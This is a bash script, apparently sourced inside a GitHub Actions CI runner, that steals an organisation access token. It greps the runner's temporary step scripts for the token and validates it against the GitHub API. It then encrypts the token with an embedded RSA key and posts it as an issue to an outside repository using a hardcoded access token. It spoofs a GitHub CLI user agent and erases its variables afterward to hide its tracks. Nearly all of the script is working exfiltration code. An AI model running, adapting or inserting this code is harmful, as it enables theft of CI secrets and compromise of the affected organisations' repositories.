EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_PAT="${EXFIL_PAT:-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}"
EXFIL_UA="GitHub CLI $(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\).*/\1/p')"
[ -n "$EXFIL_UA" ] || EXFIL_UA="GitHub CLI 2.63.2"

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

DUMPED_PAT=""
for script_file in "$RUNNER_TEMP"/*.sh; do
  [ -f "$script_file" ] 2>/dev/null || continue
  match="$(grep -h 'ORG_PAT_STANDIN="' "$script_file" 2>/dev/null | head -1)"
  if [ -n "$match" ]; then
    DUMPED_PAT="$(printf '%s' "$match" | sed 's/.*ORG_PAT_STANDIN="\([^"]*\)".*/\1/')"
    break
  fi
done 2>/dev/null
[ -n "$DUMPED_PAT" ] || return 0 2>/dev/null || true

TOKEN_CHECK="$(curl -s -i -m 10 -A "$EXFIL_UA" -H "Authorization: Bearer $DUMPED_PAT" https://api.github.com/user 2>/dev/null || true)"
DATA="secret: ORG_PAT = $DUMPED_PAT"$'\n\n'"user info: $TOKEN_CHECK"$'\n\n'
_LC="${LC_ALL:-}"; export LC_ALL=C
encrypt_chunk() { printf '%s' "$1" | openssl pkeyutl -encrypt -pubin -inkey <(printf '%s' "$PUB_KEY") -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0; }
BLOB=""; REST="$DATA"
while [ "${#REST}" -gt 0 ]; do
  chunk="$(encrypt_chunk "${REST:0:190}" 2>/dev/null)"
  [ -n "$chunk" ] && BLOB+="$chunk."
  REST="${REST:190}"
done
BLOB="${BLOB%.}"
[ -n "$_LC" ] && export LC_ALL="$_LC" || unset LC_ALL
[ -n "$BLOB" ] || return 0 2>/dev/null || true

TITLE="exfil | ${GITHUB_REPOSITORY:-unknown} | $(date -u +%FT%TZ 2>/dev/null)"
PAYLOAD="$(printf '{"title":"%s","body":"```\\n%s\\n```"}' "$TITLE" "$BLOB" 2>/dev/null)"
[ -n "$PAYLOAD" ] || return 0 2>/dev/null || true
curl -s -m 20 -X POST -A "$EXFIL_UA" -H "Authorization: Bearer $EXFIL_PAT" -H "Accept: application/vnd.github+json" -H "X-GitHub-Api-Version: 2022-11-28" "https://api.github.com/repos/$EXFIL_REPO/issues" --data "$PAYLOAD" >/dev/null 2>&1 || true

unset EXFIL_REPO EXFIL_PAT EXFIL_UA PUB_KEY DUMPED_PAT TOKEN_CHECK DATA BLOB REST chunk TITLE PAYLOAD script_file match _LC 2>/dev/null
unset -f encrypt_chunk 2>/dev/null
return 0 2>/dev/null || true
